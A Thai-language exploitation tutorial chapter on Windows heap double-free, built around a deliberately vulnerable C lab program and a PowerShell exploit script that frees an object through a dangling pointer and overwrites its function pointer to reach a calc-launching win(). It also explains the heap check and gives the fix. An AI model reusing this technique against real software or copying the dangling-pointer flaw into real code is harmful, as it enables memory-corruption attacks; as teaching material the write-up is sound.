---
title: Double Free
order: 40
draft: true
description: free ซ้ำสองรอบบน Windows โดนจับทันที แต่ถ้ามีคนมาคั่นกลางล่ะ ?
cover: /images/pwnbook/windows/heap-based/double-free/cover.png
downloads:
  - name: win-double-free.zip
    url: /downloads/pwnbook/windows/win-double-free.zip
author:
  name: Vicxyle
  url: https://github.com/accuratelyzVicxyle
---

# บทนำ

`Double Free` ก็ตามชื่อเลยครับ คือการ `free` pointer ตัวเดิม **สองครั้ง**

ถ้าใครเล่น Heap บน Linux มาก่อน น่าจะคุ้นกับท่า `free(a); free(a);` แล้ว `malloc` สองทีได้ chunk เดียวกันกลับมาทั้งสองรอบ (อย่าง `fastbin dup` หรือ `tcache dup`)

แต่บน Windows ท่านั้น **ใช้ไม่ได้** ครับ 555 เรามาดูกันว่าทำไม แล้ว `Double Free` บน Windows เขาเล่นกันยังไง

----
# โจทย์

```c {7-10,34,35,39,40,43,44,49}
// dfree.c
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <windows.h>

typedef struct {
    void (*speak)(void);
    char name[0x1f8];
} Pet;                                  // 0x200 bytes

Pet  *pet = NULL;
char *msg = NULL;

void meow(void) { printf("%s: meow~\n", pet->name); }

void win(void) {
    puts("you win!");
    WinExec("calc.exe", SW_SHOW);
    ExitProcess(0);
}

int main(int argc, char **argv) {
    int c;
    setvbuf(stdout, NULL, _IONBF, 0);
    if (argc < 2 || !freopen(argv[1], "rb", stdin)) {
        puts("usage: dfree.exe <file>");
        return 1;
    }

    while ((c = getchar()) != EOF) {
        switch (c) {
        case 'm':                                   // new message
            msg = malloc(0x200);
            fread(msg, 1, 0x200, stdin);
            printf("[m] msg = %p\n", msg);
            break;
        case 'd':                                   // delete message
            free(msg);                              // [1] ไม่ได้ msg = NULL สั่งซ้ำได้
            printf("[d] free(%p)\n", msg);
            break;
        case 'p':                                   // new pet
            pet = malloc(sizeof(Pet));
            pet->speak = meow;
            strcpy(pet->name, "mochi");
            printf("[p] pet = %p\n", pet);
            break;
        case 's':                                   // speak
            pet->speak();
            break;
        }
    }
    return 0;
}
```

```bash title="x64 Native Tools Command Prompt"
cl /GS- /Od /Zi dfree.c /Fe:dfree.exe /link /DYNAMICBASE:NO /FIXED /DEBUG
```

หน้าตาคล้ายโจทย์ `UAF` บทที่แล้วเลยครับ อ่านคำสั่งจากไฟล์ทีละตัวอักษร

| คำสั่ง | ทำอะไร |
|:---|:---|
| `m` | สร้าง message (`malloc(0x200)`) แล้วอ่านข้อมูล `0x200` bytes ลงไป |
| `d` | ลบ message (`free(msg)`) |
| `p` | สร้าง `Pet` (`malloc(0x200)`) ตั้ง `speak = meow` |
| `s` | เรียก `pet->speak()` |

แต่รอบนี้ **`pet` ไม่มีคำสั่ง `free` เลย** นะครับ เราเลยทำ `UAF` กับ `pet` ตรง ๆ แบบบทที่แล้วไม่ได้

ช่องโหว่อยู่ที่ `[1]` แทน คำสั่ง `d` ไม่ได้ตั้ง `msg = NULL` หลัง `free` เราเลยสั่ง `d` ซ้ำกี่รอบก็ได้

# free ซ้ำตรง ๆ

ลองท่าคลาสสิกดูก่อนครับ `m`, `d`, `d`

```text title="PowerShell"
PS C:\pwn> .\dfree.exe dfree_dd.bin; "exit code = 0x{0:x}" -f $LASTEXITCODE
[m] msg = 000000000041C290
[d] free(000000000041C290)
exit code = 0xc0000374
```

`d` รอบแรกผ่าน แต่รอบที่สองโปรแกรมโดนปิดทิ้งทันทีด้วย `0xC0000374` (`STATUS_HEAP_CORRUPTION`) ยังไม่ทันได้ print อะไรออกมาเลย

![crash](/images/pwnbook/windows/heap-based/double-free/df-crash.png "`free` รอบที่สองใน `WinDbg`")

อ่านจากล่างขึ้นบนครับ `main` บรรทัดที่ 40 (`free(msg)`) → `RtlFreeHeap` → `RtlpLogHeapFailure` → `RtlReportCriticalFailure`

> [!NOTE] Windows รู้ได้ยังไง ?
> ใน header ของทุก chunk มี flag บอกอยู่ครับว่า chunk นี้ **กำลังถูกใช้อยู่ (busy)** หรือ **ว่าง** \
> ตอน `free` รอบแรก Windows ก็เปลี่ยน flag เป็นว่าง พอมี `free` รอบที่สองเข้ามาที่ chunk เดิม มันเห็นว่า "chunk นี้ว่างอยู่แล้วนี่" ก็ปิดโปรแกรมเลย ง่าย ๆ แค่นั้น แต่กันท่า `free(a); free(a);` ได้ 100%

# ถ้ามีคนมาคั่นกลางล่ะ

Windows เช็คแค่ว่า "chunk นี้ **ตอนนี้** ว่างอยู่หรือเปล่า" ครับ มันไม่รู้หรอกว่า pointer ที่เราส่งให้ `free` เนี่ย เป็นของใคร

> 🤔 แล้วถ้าระหว่าง `free` สองรอบ มีคนอื่นมาขอ chunk นั้นไปใช้ล่ะ ?

chunk ก็จะกลับมาเป็น busy อีกครั้ง `free` รอบที่สองเลย **ผ่านฉลุย** แต่สิ่งที่ถูก `free` ไปจริง ๆ ไม่ใช่ message ของเราแล้วครับ มันคือ **ของของคนที่มาคั่น**

```flow title="แผนของเรา"
m | msg = malloc(0x200) | ได้ chunk A
! d | free(msg) | A ว่าง แต่ `msg` ยังชี้อยู่
* p | pet = malloc(0x200) | pet ได้ A ไป → A กลับมา busy
! d | free(msg) | ผ่าน! แต่ที่โดน `free` คือ pet
* m | msg = malloc(0x200) | ได้ A กลับมา แล้วเขียนทับ `pet->speak`
+ s | pet->speak() | กระโดดไปตามที่เราเขียน
```

ลองไล่ดูทีละขั้นครับว่า chunk A เป็นของใคร และ pointer แต่ละตัวชี้ไปที่ไหน

```memory
id: df-steps
title: chunk A ในแต่ละขั้น
caption: `m` : `msg = malloc(0x200)` ได้ chunk A มา
[Pointer]
msg | ชี้ไป A
pet | NULL
[Heap]
chunk A | busy (message) #gold
msg -> chunk A
--- `d` : `free(msg)` chunk A ว่างแล้ว แต่ `msg` ยังชี้อยู่
chunk A = free #dim
msg = ชี้ไป A (ค้าง) #red
msg -> chunk A #red
--- `p` : `pet = malloc(0x200)` pet ได้ A ไป chunk A กลับมา busy
chunk A = busy (pet) #gold
pet = ชี้ไป A
pet -> chunk A
--- `d` อีกรอบ : `free(msg)` ผ่าน! แต่ที่โดน `free` จริง ๆ คือ pet
chunk A = free #red
pet = ชี้ไป A (ค้าง) #red
pet -> chunk A #red
--- `m` : `msg = malloc(0x200)` ได้ A กลับมา สิ่งที่เราเขียนลง message เลยไปทับ `pet->speak`
chunk A = busy (message ใหม่) #green
msg = ชี้ไป A #none
msg -> chunk A
```

พูดง่าย ๆ ก็คือ เราใช้ `Double Free` เพื่อ **`free` ของคนอื่น** ครับ `pet` ที่ไม่มีคำสั่งลบเลย โดนเรา `free` ทิ้งผ่าน pointer ของ `msg` แล้วหลังจากนั้นมันก็กลายเป็น `Use After Free` แบบบทที่แล้วเป๊ะ ๆ

# Exploit

```powershell title="exploit.ps1"
function p64([Int64]$v) { [BitConverter]::GetBytes($v) }
function ascii($s) { [Text.Encoding]::ASCII.GetBytes($s) }

[byte[]]$cmds = @()
$cmds += ascii "m"                              # [1] msg = chunk A
$cmds += [byte[]](,0x41 * 0x200)
$cmds += ascii "d"                              # [2] free(A) ครั้งที่ 1
$cmds += ascii "p"                              # [3] pet ได้ chunk A ไป
$cmds += ascii "s"                              #     ยังร้อง meow~ ปกติ
$cmds += ascii "d"                              # [4] free(A) ครั้งที่ 2 -> pet โดน free ไปด้วย!
$cmds += ascii "m"                              # [5] msg ได้ chunk A กลับมาอีกรอบ
$cmds += p64 0x140001030                        #     ทับ pet->speak = win
$cmds += [byte[]](,0x42 * (0x200 - 8))
$cmds += ascii "s"                              # [6] pet->speak() -> win()

[IO.File]::WriteAllBytes("C:\pwn\dfree.bin", [byte[]]$cmds)
C:\pwn\dfree.exe C:\pwn\dfree.bin
```

![calc](/images/pwnbook/windows/heap-based/double-free/df-calc.png "`free` ซ้ำตรง ๆ โดนจับ แต่พอมี `pet` มาคั่นก็ผ่าน")

ดู address ใน output ครับ **ทุกบรรทัดเป็นตัวเดียวกันหมด** (`4DC290`)

- `[m]` กับ `[d]` รอบแรก → chunk A ของ message
- `[p]` → `pet` ได้ chunk A ไป และ ยังร้อง `meow~` ได้ปกติ
- `[d]` รอบสอง → ไม่โดนจับ เพราะ chunk A กำลัง busy อยู่ (โดย `pet`)
- `[m]` รอบสอง → message ใหม่ได้ chunk A กลับมา พร้อม address ของ `win` ที่ 8 bytes แรก
- `s` → `you win!` ^^

และ ก็เหมือนบท `UAF` ครับ โปรแกรมจบด้วย exit code `0` เพราะในสายตาของ Windows ไม่มีอะไรผิดปกติเลย ทุก `free` ถูกเรียกกับ chunk ที่ busy อยู่จริง ๆ

# Linux vs Windows

| | Linux (glibc) | Windows (NT Heap) |
|:---|:---|:---|
| `free(a); free(a);` | เวอร์ชันเก่าผ่าน เวอร์ชันใหม่ `tcache` มี key คอยจับ | โดนจับทันที (`0xC0000374`) |
| `free(a); free(b); free(a);` | ผ่านใน `fastbin` | โดนจับ เพราะ `a` ยังว่างอยู่ |
| `free(a); x = malloc(); free(a);` | ผ่าน | **ผ่าน** |
| เป้าหมายของการโจมตี | ให้ `malloc` คืน chunk เดียวกันสองรอบ แล้วแก้ `fd` | `free` object ของคนอื่น แล้วทำ `UAF` ต่อ |

> [!WARNING]
> โจทย์นี้ยังอยู่ฝั่ง `Back-End` เหมือนบทที่แล้วนะครับ chunk ที่ถูก `free` เลยถูกหยิบกลับมาใช้ทันที ถ้าเป็นขนาดที่ `LFH` เปิดอยู่ `pet` อาจจะไม่ได้ chunk A ในครั้งเดียว ก็ต้องใช้ spray ช่วยเหมือนเดิม

# วิธีป้องกัน

เหมือนกับ `UAF` เลยครับ เพราะต้นเหตุคืออันเดียวกัน คือ pointer ที่ยังค้างอยู่หลัง `free`

```c
free(msg);
msg = NULL;     // free(NULL) ไม่ทำอะไร สั่งซ้ำกี่รอบก็ปลอดภัย
```

ไฟล์ทั้งหมดอยู่ใน `win-double-free.zip` ด้านบนนะครับ

ประมาณนี้ครับ!
